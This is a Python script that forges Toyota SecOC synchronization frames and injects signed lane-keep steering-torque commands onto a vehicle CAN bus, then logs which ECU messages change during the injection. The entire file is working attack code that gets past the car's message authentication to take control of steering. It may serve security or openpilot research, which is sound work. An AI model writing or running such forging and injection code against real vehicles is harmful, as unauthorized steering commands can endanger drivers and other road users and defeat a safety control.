import sys, time, threading, collections
import os as _os
sys.path.insert(0, _os.path.join(_os.path.dirname(_os.path.abspath(__file__)), "..", "opendbc"))
if _os.environ.get("OPENDBC_PATH"):
    sys.path.insert(0, _os.environ["OPENDBC_PATH"])  # path to a comma opendbc checkout
import can
from opendbc.can import CANPacker
from opendbc.car.toyota import toyotacan
from tss3_signer import (SignerTransport, tss_application, assemble_secoc_frame,
                         STEERING_LKA, SECOC_SYNC)

TRIP   = int(sys.argv[1]) if len(sys.argv) > 1 else 1
RESET  = int(sys.argv[2]) if len(sys.argv) > 2 else 1
TORQUE = int(sys.argv[3]) if len(sys.argv) > 3 else 0
REQ    = int(sys.argv[4]) if len(sys.argv) > 4 else 1
N = 120

bus = can.Bus(interface="socketcan", channel="can0")
buf = collections.deque(maxlen=400000); lk = threading.Lock(); stop = [False]
def rx():
    while not stop[0]:
        try: m = bus.recv(0.02)
        except Exception: continue
        if m is not None:
            with lk: buf.append((time.monotonic(), m.arbitration_id, bytes(m.data)))
threading.Thread(target=rx, daemon=True).start()
def send_one(addr, data): bus.send(can.Message(arbitration_id=addr, data=bytes(data), is_extended_id=False))
def recv():
    with lk: out=[(a,d) for (_,a,d) in list(buf)]; buf.clear()
    return out
st = SignerTransport(send_one, recv)
p = CANPacker("toyota_secoc_pt_generated")

print(f"=== forging SECOC_SYNCHRONIZATION 0x00F: trip={TRIP} reset={RESET} ===")
mac28 = st.sign_sync(TRIP, RESET)
_, sync_data, _ = p.make_can_msg("SECOC_SYNCHRONIZATION", 0,
                                 {"TRIP_CNT": TRIP, "RESET_CNT": RESET, "AUTHENTICATOR": mac28})
sync_frame = bytes(sync_data)
print(f"    sync mac28=0x{mac28:07X} frame=0x00F:{sync_frame.hex()}")

print(f"=== pre-signing {N} STEERING_LKA (req={REQ} torque={TORQUE}) ===")
frames = []
for i in range(N):
    _, d, _ = toyotacan.create_steer_command(p, TORQUE, REQ)
    pay4 = bytes(d[:4])
    r = st.sign(tss_application(STEERING_LKA, pay4, (i % 250) + 1), (i % 250) + 1)
    if r.status == 0: frames.append(assemble_secoc_frame(pay4, r))
print(f"    signed {len(frames)}/{N}")

def capture(dur):
    t0 = time.monotonic(); time.sleep(dur)
    with lk: return [(a, d) for (t, a, d) in list(buf) if t >= t0]
def summarize(rows, tag):
    byid = collections.defaultdict(list)
    for a, d in rows: byid[a].append(d)
    print(f"--- {tag}: {len(rows)} frames, ids={sorted(hex(k) for k in byid)}")
    for a in sorted(byid):
        uniq = list(dict.fromkeys(d.hex() for d in byid[a]))
        print(f"    0x{a:03X} x{len(byid[a])} distinct={len(uniq)} :: {uniq[0]}" + (f" ... {uniq[-1]}" if len(uniq) > 1 else ""))
    return byid

print("=== PHASE A: baseline 2s ===")
base = summarize(capture(2.0), "baseline")

print("=== PHASE B: broadcast 0x00F, then +signed 0x2E4 @42Hz ===")
res = {}
th = threading.Thread(target=lambda: res.setdefault('rows', capture(3.2))); th.start()
# latch trip first: 6x 0x00F over ~0.6s
for _ in range(6): send_one(SECOC_SYNC, sync_frame); time.sleep(0.1)
# then LKA @42Hz with 0x00F maintained ~10Hz
for i in range(N):
    send_one(STEERING_LKA, frames[i % len(frames)])
    if i % 4 == 0: send_one(SECOC_SYNC, sync_frame)
    time.sleep(0.024)
th.join()
inj = summarize(res['rows'], "during-injection")

print("=== per-ID change (distinct baseline -> injection) ===")
for a in sorted(set(base) | set(inj)):
    if a in (STEERING_LKA, SECOC_SYNC): continue
    b = len(set(d.hex() for d in base.get(a, []))); v = len(set(d.hex() for d in inj.get(a, [])))
    flag = "  <-- CHANGED" if v > b else ""
    print(f"  0x{a:03X}: baseline={b} injection={v}{flag}")
new_ids = sorted(set(inj) - set(base) - {STEERING_LKA, SECOC_SYNC})
print("  NEW ids during injection:", [hex(x) for x in new_ids] or "(none)")
stop[0] = True; time.sleep(0.1); bus.shutdown()
print("=== done ===")
